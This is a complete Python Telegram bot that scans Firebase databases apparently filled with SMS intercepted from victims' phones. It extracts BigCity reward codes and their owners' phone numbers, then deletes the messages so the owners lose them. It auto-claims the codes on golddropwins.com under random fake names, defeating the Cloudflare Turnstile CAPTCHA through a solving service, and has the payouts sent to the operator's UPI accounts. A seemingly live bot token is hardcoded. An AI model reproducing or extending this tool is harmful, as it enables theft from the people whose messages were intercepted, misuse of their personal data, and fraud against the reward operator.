#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
BIGCITY TELEGRAM BOT (BUTTON UI) + FAST DELETE + XSOLVE + AUTO-REDEEM (UPI)
"""

import asyncio
import json
import os
import random
import re
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

import requests as std_requests
from curl_cffi import requests as cffi_requests
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.support.ui import WebDriverWait
from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    Update,
)
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)
from webdriver_manager.chrome import ChromeDriverManager

# ═══════════════════════════════════════════════════════
# YAHAN APNA BOT TOKEN AUR DATA FOLDER PATH DALEIN
# ═══════════════════════════════════════════════════════
BOT_TOKEN = "9138604591:AAHM_WiDZJ9OqwDqccvRqjGjgqTxysQ0vBQ"  # <-- Yahan apna Telegram Bot Token daalein (ya Railway env BOT_TOKEN use karein)
DATA_DIR = ""   # <-- Optional: jaise "/data" (Railway volume ke liye), khali chhodne par script folder use hoga

# ═══════════════════════════════════════════════════════
# PATHS & CONSTANTS
# ═══════════════════════════════════════════════════════
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
STORAGE_DIR = (DATA_DIR.strip() or os.environ.get("DATA_DIR", "").strip() or BASE_DIR)
os.makedirs(STORAGE_DIR, exist_ok=True)

CONFIG_FILE = os.path.join(STORAGE_DIR, "config.json")
SEEN_FILE = os.path.join(STORAGE_DIR, "bigcity_seen.json")
INVALID_FILE = os.path.join(STORAGE_DIR, "invalid_codes.txt")

SMS_KEYWORDS = ["sms", "message", "inbox", "forward", "text"]
DEFAULT_PREFIXES = ["CE", "CF", "CG", "CH", "CI"]
BASE_LAST = 10
TIMEOUT = 10
DELETE_TIMEOUT = 4
XSOLVE_TASK_URL = "https://api.xsolve.me/task"

RANDOM_NAMES = [
    "Rohan Sharma",
    "Aman Verma",
    "Vikash Gupta",
    "Ankit Kumar",
    "Saurabh Yadav",
    "Priya Mishra",
    "Neha Singh",
    "Pooja Tiwari",
]

# ⚠️ Site F12 inspect karke in selectors ko exact match karein
SELECTORS = {
    "code_input": (
        "input[placeholder*='Winning Code' i], input[name*='code' i], "
        "input#code, input#winningCode, input[placeholder*='code' i]"
    ),
    "name_input": (
        "input[placeholder*='Full Name' i], input[name*='name' i], "
        "input#name, input#fullName"
    ),
    "phone_input": (
        "input[placeholder*='Mobile' i], input[type='tel'], "
        "input[name*='phone' i], input[name*='mobile' i], input#phone, input#mobile"
    ),
    "terms_checkbox": (
        "input[type='checkbox'], label[for*='term' i], "
        "div[class*='checkbox' i] input[type='checkbox']"
    ),
    "get_otp_btn": (
        "button:has-text('GET OTP'), button[type='submit'], "
        "button[id*='otp' i], button[class*='otp' i], input[type='submit']"
    ),
    "otp_input": (
        "input[placeholder*='OTP' i], input[name*='otp' i], "
        "input#otp, input[autocomplete='one-time-code']"
    ),
    "verify_otp_btn": (
        "button[id*='verify' i], button[class*='verify' i], button[type='submit']"
    ),
    "upi_option": (
        "button[value*='upi' i], label[for*='upi' i], "
        "div[class*='upi' i], [data-method*='upi' i]"
    ),
    "upi_id_input": (
        "input[placeholder*='UPI' i], input[name*='upi' i], input#upi, input#upiId"
    ),
    "withdraw_btn": (
        "button[id*='withdraw' i], button[id*='claim' i], "
        "button[id*='submit' i], button[type='submit']"
    ),
}

# Bottom Reply Buttons
BTN_SCAN_ALL = "⚡ Scan Firebases"
BTN_STATUS = "📊 My Profile / Status"
BTN_SET_KEY = "🔑 Set XSolve Key"
BTN_BATCH = "🏷️ Batch Prefix"
BTN_MY_UPIS = "💳 My UPIs"
BTN_ADD_UPI = "➕ Add UPI"
BTN_DEL_UPI = "➖ Remove UPI"
BTN_MY_FBS = "🔥 My Firebases"
BTN_ADD_FB = "➕ Add Firebase"
BTN_DEL_FB = "➖ Remove Firebase"
BTN_CLEAR_SEEN = "🧹 Clear Seen"

MAIN_KEYBOARD = ReplyKeyboardMarkup(
    [
        [BTN_SCAN_ALL, BTN_STATUS],
        [BTN_SET_KEY, BTN_BATCH],
        [BTN_MY_UPIS, BTN_ADD_UPI, BTN_DEL_UPI],
        [BTN_MY_FBS, BTN_ADD_FB, BTN_DEL_FB],
        [BTN_CLEAR_SEEN],
    ],
    resize_keyboard=True,
)

CANCEL_MARKUP = InlineKeyboardMarkup(
    [[InlineKeyboardButton("❌ Cancel Operation", callback_data="cancel_op")]]
)

SEEN_CACHE = set()
DELETE_POOL = ThreadPoolExecutor(max_workers=10)


def escape_md(text: str) -> str:
    return re.sub(r"([_*`\[])", r"\\\1", str(text or ""))


# ═══════════════════════════════════════════════════════
# CONFIG & CACHE HELPERS
# ═══════════════════════════════════════════════════════
def load_config() -> dict:
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, encoding="utf-8") as f:
            data = json.load(f)
            if isinstance(data, dict):
                data.setdefault("upis", [])
                if data.get("upi_id") and data["upi_id"] not in data["upis"]:
                    data["upis"].insert(0, data["upi_id"])
                data.setdefault("firebases", [])
                data.setdefault("prefixes", list(DEFAULT_PREFIXES))
                return data
    return {
        "upis": [],
        "firebases": [],
        "prefixes": list(DEFAULT_PREFIXES),
    }


def save_config(cfg: dict) -> None:
    if cfg.get("upis"):
        cfg["upi_id"] = cfg["upis"][0]
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(cfg, f, indent=2, ensure_ascii=False)


def load_seen() -> None:
    global SEEN_CACHE
    try:
        with open(SEEN_FILE, encoding="utf-8") as f:
            SEEN_CACHE = set(json.load(f))
    except Exception:
        SEEN_CACHE = set()


def save_seen() -> None:
    try:
        with open(SEEN_FILE, "w", encoding="utf-8") as f:
            json.dump(list(SEEN_CACHE), f)
    except Exception:
        pass


def get_active_prefixes(cfg: dict) -> tuple[str, ...]:
    raw = cfg.get("prefixes", DEFAULT_PREFIXES)
    if isinstance(raw, str):
        parts = [p.strip().upper() for p in raw.replace(",", " ").split() if p.strip()]
    elif isinstance(raw, list):
        parts = [str(p).strip().upper() for p in raw if str(p).strip()]
    else:
        parts = list(DEFAULT_PREFIXES)

    if not parts or any(p in ("ALL", "OFF", "NONE", "*") for p in parts):
        return ()
    return tuple(parts)


def matches_prefix(code: str, prefixes: tuple[str, ...]) -> bool:
    if not prefixes:
        return True
    return bool(code) and code.strip().upper().startswith(prefixes)


# ═══════════════════════════════════════════════════════
# FIREBASE SCANNER & FAST DELETE
# ═══════════════════════════════════════════════════════
def valid_phone(m) -> str:
    m = re.sub(r"[^0-9]", "", str(m or ""))
    if len(m) == 12 and m.startswith("91"):
        m = m[2:]
    return m if len(m) == 10 and m[0] in "6789" else ""


def deep_phone_search(obj) -> str:
    if isinstance(obj, str):
        return valid_phone(obj)
    if isinstance(obj, dict):
        for k in ("mobNo", "phoneNumber", "phone", "mobile", "number", "to", "address"):
            if obj.get(k):
                r = valid_phone(obj[k])
                if r:
                    return r
        for v in obj.values():
            r = deep_phone_search(v)
            if r:
                return r
    if isinstance(obj, list):
        for v in obj:
            r = deep_phone_search(v)
            if r:
                return r
    return ""


def get_actual_time(ts_str) -> str:
    if not ts_str:
        return "Unknown"
    s = str(ts_str).strip()
    if s.isdigit() and len(s) >= 10:
        try:
            ts = int(s) / 1000 if len(s) > 10 else int(s)
            return datetime.fromtimestamp(ts).strftime("%d-%b-%Y %I:%M:%S %p")
        except Exception:
            pass
    return s


def parse_bigcity_strict(text: str):
    lower_text = text.lower()
    if (
        "jm-bgcity" not in lower_text
        and "bigcity" not in lower_text
        and "bgcity" not in lower_text
    ):
        return None
    if "golddropwins.com" not in lower_text:
        return None
    m = re.search(r"Reward Code is\s+([A-Z0-9]{6,})", text, re.I)
    if m:
        return {"code": m.group(1).strip().upper()}
    return None


def fb_get(session, base: str, path: str):
    base = base.rstrip("/")
    path = path.lstrip("/")
    try:
        r = session.get(f"{base}/{path}", timeout=TIMEOUT)
        if r.status_code == 200:
            return True, r.json()
        return False, None
    except Exception:
        return False, None


def delete_fb_message_fast(session, hit: dict) -> bool:
    base = hit["db"].rstrip("/")
    parts = hit["key"].split("|")
    if len(parts) != 4:
        return False
    _, node, did, mk = parts
    url = f"{base}/{node}/{did}/{mk}.json"
    try:
        r = session.delete(url, timeout=DELETE_TIMEOUT)
        return r.status_code in (200, 204)
    except Exception:
        return False


def scan_single_db(session, base: str) -> list[dict]:
    base = base.rstrip("/")
    hits = []
    phone_map = {}

    ok, clients = fb_get(session, base, "clients.json")
    if ok and isinstance(clients, dict):
        for d, dev in clients.items():
            p = deep_phone_search(dev)
            if p:
                phone_map[d] = p

    ok_root, root = fb_get(session, base, ".json?shallow=true")
    active_nodes = set()
    if ok_root and isinstance(root, dict):
        for n in root.keys():
            if not n.startswith(".") and any(word in n.lower() for word in SMS_KEYWORDS):
                active_nodes.add(n)

    for node in active_nodes:
        ok_node, node_data = fb_get(
            session, base, f'{node}.json?orderBy="$key"&limitToLast={BASE_LAST}'
        )
        if not ok_node or not isinstance(node_data, dict):
            continue

        for did, device_msgs in node_data.items():
            if did == "webhookEvent" or not isinstance(device_msgs, dict):
                continue
            for mk, m in device_msgs.items():
                if not isinstance(m, dict):
                    continue

                text = str(
                    m.get("message", "")
                    or m.get("body", "")
                    or m.get("text", "")
                    or m.get("sms", "")
                )
                sender = str(
                    m.get("sender", "") or m.get("from", "") or m.get("address", "")
                )
                raw_ts = str(
                    m.get("dateTime", "")
                    or m.get("time", "")
                    or m.get("timestamp", "")
                )

                if not text.strip():
                    continue

                details = parse_bigcity_strict(f"{sender} {text}")
                if not details:
                    continue

                msg_phone = deep_phone_search(m)
                final_phone = msg_phone or phone_map.get(did, "")
                display_phone = f"+91{final_phone}" if final_phone else "Unknown"
                key = f"{base}|{node}|{did}|{mk}"

                hits.append({
                    "db": base,
                    "phone": display_phone,
                    "raw_phone": final_phone,
                    "node": node,
                    "key": key,
                    "time": get_actual_time(raw_ts),
                    "raw_text": text,
                    "details": details,
                })

    return hits


# ═══════════════════════════════════════════════════════
# XSOLVE TURNSTILE SOLVER & AUTO-REDEEM
# ═══════════════════════════════════════════════════════
def _extract_token_from_json(data) -> str | None:
    if not isinstance(data, dict):
        return None
    for key in ("token", "solution", "value", "turnstileToken", "cf_token"):
        val = data.get(key)
        if isinstance(val, str) and len(val) > 10:
            return val
    for nested_key in ("data", "result", "solution"):
        nested = data.get(nested_key)
        if isinstance(nested, dict):
            tok = _extract_token_from_json(nested)
            if tok:
                return tok
    return None


def solve_turnstile_xsolve(api_key: str, sitekey: str, pageurl: str, timeout: int = 75) -> str:
    headers = {
        "X-Api-Key": api_key.strip(),
        "Content-Type": "application/json",
    }
    payload = {
        "mode": "turnstile",
        "url": pageurl,
        "sitekey": sitekey,
    }
    resp = std_requests.post(XSOLVE_TASK_URL, headers=headers, json=payload, timeout=15)
    resp.raise_for_status()
    data = resp.json()

    direct_token = _extract_token_from_json(data)
    if direct_token:
        return direct_token

    task_id = data.get("taskId") or data.get("id") or data.get("task_id")
    if not task_id and isinstance(data.get("data"), dict):
        task_id = data["data"].get("taskId") or data["data"].get("id")

    if not task_id:
        raise RuntimeError(f"XSolve task ID nahi mila: {data}")

    deadline = time.time() + timeout
    poll_urls = [
        f"{XSOLVE_TASK_URL}/{task_id}",
        f"https://api.xsolve.me/result/{task_id}",
    ]

    while time.time() < deadline:
        time.sleep(2.5)
        for p_url in poll_urls:
            try:
                r = std_requests.get(p_url, headers=headers, timeout=12)
                if r.status_code == 404:
                    continue
                r.raise_for_status()
                pdata = r.json()
                tok = _extract_token_from_json(pdata)
                if tok:
                    return tok
                status = str(pdata.get("status", "")).lower()
                if status in ("failed", "error", "invalid"):
                    raise RuntimeError(f"XSolve task failed: {pdata}")
            except RuntimeError:
                raise
            except Exception:
                continue

    raise TimeoutError("XSolve token timeout ho gaya.")


def extract_turnstile_sitekey(driver) -> str | None:
    selectors = [
        ".cf-turnstile",
        "[data-sitekey]",
        'div[class*="turnstile"]',
        'div[class*="cf-turnstile"]',
    ]
    for sel in selectors:
        try:
            el = driver.find_element(By.CSS_SELECTOR, sel)
            sk = el.get_attribute("data-sitekey")
            if sk:
                return sk.strip()
        except Exception:
            continue
    return None


def inject_turnstile_token(driver, token: str) -> None:
    safe_token = json.dumps(token)
    driver.execute_script(
        f"""
        (function() {{
            const tok = {safe_token};
            const inputs = document.querySelectorAll(
                'input[name="cf-turnstile-response"], textarea[name="cf-turnstile-response"], input[id*="turnstile" i]'
            );
            inputs.forEach((el) => {{
                el.value = tok;
                el.dispatchEvent(new Event("input", {{ bubbles: true }}));
                el.dispatchEvent(new Event("change", {{ bubbles: true }}));
            }});
            if (typeof window.turnstileCallback === "function") {{
                window.turnstileCallback(tok);
            }}
            if (typeof window.onTurnstileSuccess === "function") {{
                window.onTurnstileSuccess(tok);
            }}
        }})();
        """
    )


def _fill_first_matching(driver, wait, css_selector: str, value: str, required: bool = False) -> bool:
    if not value:
        return not required
    try:
        el = (
            wait.until(EC.presence_of_element_located((By.CSS_SELECTOR, css_selector)))
            if required
            else driver.find_element(By.CSS_SELECTOR, css_selector)
        )
        driver.execute_script("arguments[0].scrollIntoView({block: 'center'});", el)
        el.clear()
        el.send_keys(value)
        driver.execute_script(
            "arguments[0].dispatchEvent(new Event('input', {bubbles: true}));"
            "arguments[0].dispatchEvent(new Event('change', {bubbles: true}));",
            el,
        )
        return True
    except Exception:
        return not required


def _click_first_matching(driver, css_selector: str) -> bool:
    try:
        el = driver.find_element(By.CSS_SELECTOR, css_selector)
        driver.execute_script("arguments[0].scrollIntoView({block: 'center'});", el)
        try:
            el.click()
        except Exception:
            driver.execute_script("arguments[0].click();", el)
        return True
    except Exception:
        return False


def redeem_code_upi_golddrop(
    code: str,
    api_key: str,
    phone: str = "",
    fallback_phone: str = "",
    upi_id: str = "",
    headless: bool = False,
) -> tuple[bool, str]:
    options = webdriver.ChromeOptions()
    if headless:
        options.add_argument("--headless=new")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--start-maximized")

    driver = webdriver.Chrome(
        service=Service(ChromeDriverManager().install()),
        options=options,
    )

    try:
        driver.get("https://www.golddropwins.com/")
        wait = WebDriverWait(driver, 20)
        time.sleep(2.5)

        sitekey = extract_turnstile_sitekey(driver)
        if not sitekey:
            return False, "Turnstile sitekey nahi mila."

        token = solve_turnstile_xsolve(
            api_key=api_key,
            sitekey=sitekey,
            pageurl=driver.current_url,
        )

        chosen_name = random.choice(RANDOM_NAMES)
        chosen_phone = valid_phone(phone) or valid_phone(fallback_phone)

        if not _fill_first_matching(driver, wait, SELECTORS["code_input"], code, required=True):
            return False, "Winning Code input nahi mila."

        _fill_first_matching(driver, wait, SELECTORS["name_input"], chosen_name, required=False)
        _fill_first_matching(driver, wait, SELECTORS["phone_input"], chosen_phone, required=False)
        _click_first_matching(driver, SELECTORS["terms_checkbox"])

        inject_turnstile_token(driver, token)
        time.sleep(1)

        if not _click_first_matching(driver, SELECTORS["get_otp_btn"]):
            return False, "GET OTP button click nahi ho paya."

        time.sleep(3)
        body_text = driver.find_element(By.TAG_NAME, "body").text.lower()
        fail_words = ["invalid", "expired", "already", "wrong", "not found", "used", "limit"]
        if any(w in body_text for w in fail_words) and "otp" not in body_text:
            return False, f"Code invalid/rejected ({chosen_name} | {chosen_phone or 'no-phone'})."

        if upi_id:
            _click_first_matching(driver, SELECTORS["upi_option"])
            _fill_first_matching(driver, wait, SELECTORS["upi_id_input"], upi_id, required=False)
            _click_first_matching(driver, SELECTORS["withdraw_btn"])

        return (
            True,
            f"Stage 1 submitted (Name: {chosen_name}, Phone: {chosen_phone or 'N/A'}) — OTP/UPI step check karein.",
        )

    except Exception as e:
        return False, f"Redeem error: {e}"
    finally:
        driver.quit()


# ═══════════════════════════════════════════════════════
# SCAN & PROCESS FLOW
# ═══════════════════════════════════════════════════════
async def run_scan_on_urls(update: Update, urls: list[str]) -> None:
    global SEEN_CACHE
    cfg = load_config()
    if update.effective_chat and not cfg.get("chat_id"):
        cfg["chat_id"] = update.effective_chat.id
        save_config(cfg)

    prefixes = get_active_prefixes(cfg)
    await update.message.reply_text(
        f"🔍 `{len(urls)}` Firebase URLs scan ho rahe hain...",
        parse_mode="Markdown",
        reply_markup=MAIN_KEYBOARD,
    )

    session = cffi_requests.Session(impersonate="chrome120")
    session.headers.update({"User-Agent": "Mozilla/5.0"})

    all_hits = []
    for url in urls:
        try:
            all_hits.extend(await asyncio.to_thread(scan_single_db, session, url))
        except Exception:
            continue

    matched_hits = []
    for h in all_hits:
        if h["key"] in SEEN_CACHE:
            continue
        code = h["details"].get("code", "").upper()
        if not matches_prefix(code, prefixes):
            continue
        matched_hits.append(h)

    if not matched_hits:
        await update.message.reply_text(
            "❌ Matching prefix ka koi naya BigCity code nahi mila.",
            reply_markup=MAIN_KEYBOARD,
        )
        return

    delete_futures = []
    for hit in matched_hits:
        code = hit["details"]["code"]
        db_name = hit["db"].split("//")[-1].split("-default")[0]

        delete_futures.append(DELETE_POOL.submit(delete_fb_message_fast, session, hit))
        SEEN_CACHE.add(hit["key"])

        msg = (
            f"⚡ **BigCity Code Detected:** `{escape_md(code)}`\n"
            f"📱 Phone: `{escape_md(hit['phone'])}`\n"
            f"🌐 DB: `{escape_md(db_name)}`\n"
            f"📂 Node: `{escape_md(hit['node'])}`\n"
            f"⏰ Time: `{escape_md(hit['time'])}`"
        )
        await update.message.reply_text(msg, parse_mode="Markdown")

    save_seen()

    deleted_count = sum(1 for fut in delete_futures if fut.result())
    await update.message.reply_text(
        f"🗑️ Firebase delete: `{deleted_count}/{len(delete_futures)}` messages removed.",
        parse_mode="Markdown",
    )

    xsolve_key = cfg.get("xsolve_key")
    if not xsolve_key:
        await update.message.reply_text(
            "⚠️ XSolve key set nahi hai (`🔑 Set XSolve Key` se set karein) — auto-redeem skip kiya gaya.",
            reply_markup=MAIN_KEYBOARD,
        )
        return

    active_upi = cfg["upis"][0] if cfg.get("upis") else cfg.get("upi_id", "")
    invalid_codes = []

    for hit in matched_hits:
        code = hit["details"]["code"]
        ok_redeem, detail_msg = await asyncio.to_thread(
            redeem_code_upi_golddrop,
            code=code,
            api_key=xsolve_key,
            phone=hit.get("raw_phone", ""),
            fallback_phone=cfg.get("fallback_phone", ""),
            upi_id=active_upi,
            headless=bool(cfg.get("headless", False)),
        )
        if ok_redeem:
            await update.message.reply_text(
                f"✅ `{escape_md(code)}`: {escape_md(detail_msg)}",
                parse_mode="Markdown",
            )
        else:
            invalid_codes.append(code)
            await update.message.reply_text(
                f"❌ `{escape_md(code)}`: {escape_md(detail_msg)}",
                parse_mode="Markdown",
            )

    if invalid_codes:
        with open(INVALID_FILE, "w", encoding="utf-8") as f:
            for c in invalid_codes:
                f.write(c + "\n")
        with open(INVALID_FILE, "rb") as f:
            await update.message.reply_document(
                document=f,
                filename="invalid_codes.txt",
                caption=f"❌ {len(invalid_codes)} failed/invalid codes",
                reply_markup=MAIN_KEYBOARD,
            )


# ═══════════════════════════════════════════════════════
# BUTTON & MESSAGE HANDLERS
# ═══════════════════════════════════════════════════════
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data.pop("awaiting", None)
    cfg = load_config()
    if update.effective_chat:
        cfg["chat_id"] = update.effective_chat.id
        save_config(cfg)

    await update.message.reply_text(
        "🎛️ **BigCity Control Panel Ready!**\nNeeche diye gaye buttons use karein ya Firebase URLs bhejein.",
        parse_mode="Markdown",
        reply_markup=MAIN_KEYBOARD,
    )


async def cancel_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    context.user_data.pop("awaiting", None)
    await query.edit_message_text("❌ Operation cancelled.")
    await query.message.reply_text("Main menu:", reply_markup=MAIN_KEYBOARD)


async def handle_buttons_and_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global SEEN_CACHE
    msg = update.message
    if not msg:
        return

    text = (msg.text or "").strip()
    cfg = load_config()

    if text == BTN_SCAN_ALL:
        context.user_data.pop("awaiting", None)
        fbs = cfg.get("firebases", [])
        if not fbs:
            await msg.reply_text(
                "⚠️ Koi Firebase saved nahi hai. Pehle `➕ Add Firebase` dabayein ya URLs bhejein.",
                parse_mode="Markdown",
                reply_markup=MAIN_KEYBOARD,
            )
            return
        await run_scan_on_urls(update, fbs)
        return

    if text == BTN_STATUS:
        context.user_data.pop("awaiting", None)
        key_ok = "✅ Set" if cfg.get("xsolve_key") else "❌ Not Set"
        prefixes = ", ".join(get_active_prefixes(cfg)) or "ALL"
        upis = cfg.get("upis", [])
        fbs = cfg.get("firebases", [])
        await msg.reply_text(
            f"👤 **Profile & Status**\n"
            f"• XSolve Key: `{key_ok}`\n"
            f"• Prefixes: `{escape_md(prefixes)}`\n"
            f"• Saved UPIs: `{len(upis)}`\n"
            f"• Saved Firebases: `{len(fbs)}`\n"
            f"• Seen Messages: `{len(SEEN_CACHE)}`",
            parse_mode="Markdown",
            reply_markup=MAIN_KEYBOARD,
        )
        return

    if text == BTN_SET_KEY:
        context.user_data["awaiting"] = "xsolve_key"
        await msg.reply_text(
            "🔑 **Apni XSolve API Key bhejein:**",
            parse_mode="Markdown",
            reply_markup=CANCEL_MARKUP,
        )
        return

    if text == BTN_BATCH:
        context.user_data["awaiting"] = "batch_prefix"
        current = ", ".join(get_active_prefixes(cfg)) or "ALL"
        await msg.reply_text(
            f"🏷️ **Current Prefixes:** `{escape_md(current)}`\n"
            "Naye prefixes bhejein (jaise `CE,CF,CG,CH,CI` ya `ALL`):",
            parse_mode="Markdown",
            reply_markup=CANCEL_MARKUP,
        )
        return

    if text == BTN_MY_UPIS:
        context.user_data.pop("awaiting", None)
        upis = cfg.get("upis", [])
        if not upis:
            await msg.reply_text("💳 Koi UPI saved nahi hai.", reply_markup=MAIN_KEYBOARD)
            return
        lines = "\n".join(f"{i+1}. `{escape_md(u)}`" for i, u in enumerate(upis))
        await msg.reply_text(f"💳 **Saved UPIs:**\n{lines}", parse_mode="Markdown", reply_markup=MAIN_KEYBOARD)
        return

    if text == BTN_ADD_UPI:
        context.user_data["awaiting"] = "add_upi"
        await msg.reply_text(
            "➕ **UPI ID bhejein** (jaise `name@upi`):",
            parse_mode="Markdown",
            reply_markup=CANCEL_MARKUP,
        )
        return

    if text == BTN_DEL_UPI:
        upis = cfg.get("upis", [])
        if not upis:
            await msg.reply_text("⚠️ Hatane ke liye koi UPI nahi hai.", reply_markup=MAIN_KEYBOARD)
            return
        context.user_data["awaiting"] = "del_upi"
        lines = "\n".join(f"`{i+1}` → `{escape_md(u)}`" for i, u in enumerate(upis))
        await msg.reply_text(
            f"➖ **Kis UPI ko hatana hai?** Number ya UPI ID bhejein:\n{lines}",
            parse_mode="Markdown",
            reply_markup=CANCEL_MARKUP,
        )
        return

    if text == BTN_MY_FBS:
        context.user_data.pop("awaiting", None)
        fbs = cfg.get("firebases", [])
        if not fbs:
            await msg.reply_text("🔥 Koi Firebase URL saved nahi hai.", reply_markup=MAIN_KEYBOARD)
            return
        lines = "\n".join(f"{i+1}. `{escape_md(u)}`" for i, u in enumerate(fbs))
        await msg.reply_text(
            f"🔥 **Saved Firebases ({len(fbs)}):**\n{lines}",
            parse_mode="Markdown",
            reply_markup=MAIN_KEYBOARD,
        )
        return

    if text == BTN_ADD_FB:
        context.user_data["awaiting"] = "add_fb"
        await msg.reply_text(
            "➕ **Firebase RTDB URLs bhejein** (line by line ya `.txt` file):",
            parse_mode="Markdown",
            reply_markup=CANCEL_MARKUP,
        )
        return

    if text == BTN_DEL_FB:
        fbs = cfg.get("firebases", [])
        if not fbs:
            await msg.reply_text("⚠️ Hatane ke liye koi Firebase URL nahi hai.", reply_markup=MAIN_KEYBOARD)
            return
        context.user_data["awaiting"] = "del_fb"
        lines = "\n".join(f"`{i+1}` → `{escape_md(u)}`" for i, u in enumerate(fbs))
        await msg.reply_text(
            f"➖ **Kis Firebase ko hatana hai?** Number ya URL bhejein:\n{lines}",
            parse_mode="Markdown",
            reply_markup=CANCEL_MARKUP,
        )
        return

    if text == BTN_CLEAR_SEEN:
        context.user_data.pop("awaiting", None)
        SEEN_CACHE.clear()
        save_seen()
        await msg.reply_text("🧹 Seen cache clear ho gaya.", reply_markup=MAIN_KEYBOARD)
        return

    awaiting = context.user_data.get("awaiting")
    if awaiting == "xsolve_key" and text:
        cfg["xsolve_key"] = text
        save_config(cfg)
        context.user_data.pop("awaiting", None)
        await msg.reply_text("✅ XSolve API key saved!", reply_markup=MAIN_KEYBOARD)
        return

    if awaiting == "batch_prefix" and text:
        parts = [p.strip().upper() for p in text.replace(",", " ").split() if p.strip()]
        cfg["prefixes"] = ["ALL"] if any(p in ("ALL", "OFF", "NONE", "*") for p in parts) else parts
        save_config(cfg)
        context.user_data.pop("awaiting", None)
        disp = ", ".join(get_active_prefixes(cfg)) or "ALL"
        await msg.reply_text(
            f"✅ Batch prefixes updated: `{escape_md(disp)}`",
            parse_mode="Markdown",
            reply_markup=MAIN_KEYBOARD,
        )
        return

    if awaiting == "add_upi" and text:
        new_upis = [u.strip() for u in text.replace(",", "\n").splitlines() if u.strip()]
        upis = cfg.get("upis", [])
        for u in new_upis:
            if u not in upis:
                upis.append(u)
        cfg["upis"] = upis
        save_config(cfg)
        context.user_data.pop("awaiting", None)
        await msg.reply_text("✅ UPI saved!", reply_markup=MAIN_KEYBOARD)
        return

    if awaiting == "del_upi" and text:
        upis = cfg.get("upis", [])
        removed = None
        if text.isdigit():
            idx = int(text) - 1
            if 0 <= idx < len(upis):
                removed = upis.pop(idx)
        elif text in upis:
            upis.remove(text)
            removed = text
        cfg["upis"] = upis
        save_config(cfg)
        context.user_data.pop("awaiting", None)
        if removed:
            await msg.reply_text(
                f"🗑️ Removed UPI: `{escape_md(removed)}`",
                parse_mode="Markdown",
                reply_markup=MAIN_KEYBOARD,
            )
        else:
            await msg.reply_text("❌ Matching UPI nahi mila.", reply_markup=MAIN_KEYBOARD)
        return

    urls = []
    if msg.document:
        file = await msg.document.get_file()
        tmp = tempfile.NamedTemporaryFile(delete=False, suffix=".txt")
        await file.download_to_drive(tmp.name)
        with open(tmp.name, encoding="utf-8") as f:
            urls = [line.strip().rstrip("/") for line in f if line.strip().startswith("http")]
        os.unlink(tmp.name)
    elif text:
        urls = [line.strip().rstrip("/") for line in text.splitlines() if line.strip().startswith("http")]

    if awaiting == "add_fb":
        if not urls:
            await msg.reply_text("❌ Valid `http` Firebase URL bhejein.", parse_mode="Markdown")
            return
        fbs = cfg.get("firebases", [])
        added = 0
        for u in urls:
            if u not in fbs:
                fbs.append(u)
                added += 1
        cfg["firebases"] = fbs
        save_config(cfg)
        context.user_data.pop("awaiting", None)
        await msg.reply_text(f"✅ `{added}` Firebase URL(s) add ho gaye!", parse_mode="Markdown", reply_markup=MAIN_KEYBOARD)
        return

    if awaiting == "del_fb" and text:
        fbs = cfg.get("firebases", [])
        removed = None
        if text.isdigit():
            idx = int(text) - 1
            if 0 <= idx < len(fbs):
                removed = fbs.pop(idx)
        else:
            clean_t = text.rstrip("/")
            if clean_t in fbs:
                fbs.remove(clean_t)
                removed = clean_t
        cfg["firebases"] = fbs
        save_config(cfg)
        context.user_data.pop("awaiting", None)
        if removed:
            await msg.reply_text(
                f"🗑️ Removed Firebase: `{escape_md(removed)}`",
                parse_mode="Markdown",
                reply_markup=MAIN_KEYBOARD,
            )
        else:
            await msg.reply_text("❌ Matching Firebase nahi mila.", reply_markup=MAIN_KEYBOARD)
        return

    if urls:
        await run_scan_on_urls(update, urls)
    else:
        await msg.reply_text(
            "Neeche ke buttons use karein ya Firebase URLs bhejein.",
            reply_markup=MAIN_KEYBOARD,
        )


# ═══════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════
def main():
    load_seen()
    cfg = load_config()

    token = (
        BOT_TOKEN.strip()
        or os.environ.get("BOT_TOKEN", "").strip()
        or str(cfg.get("bot_token") or "").strip()
    )
    if not token or token == "YOUR_BOT_TOKEN_HERE":
        print("❌ Script ke upar BOT_TOKEN = '...' mein apna Telegram bot token daalein.")
        return

    app = Application.builder().token(token).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CallbackQueryHandler(cancel_callback, pattern="^cancel_op$"))
    app.add_handler(
        MessageHandler(
            (filters.TEXT & ~filters.COMMAND) | filters.Document.TXT,
            handle_buttons_and_input,
        )
    )

    print("🤖 Button UI Bot chal raha hai...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
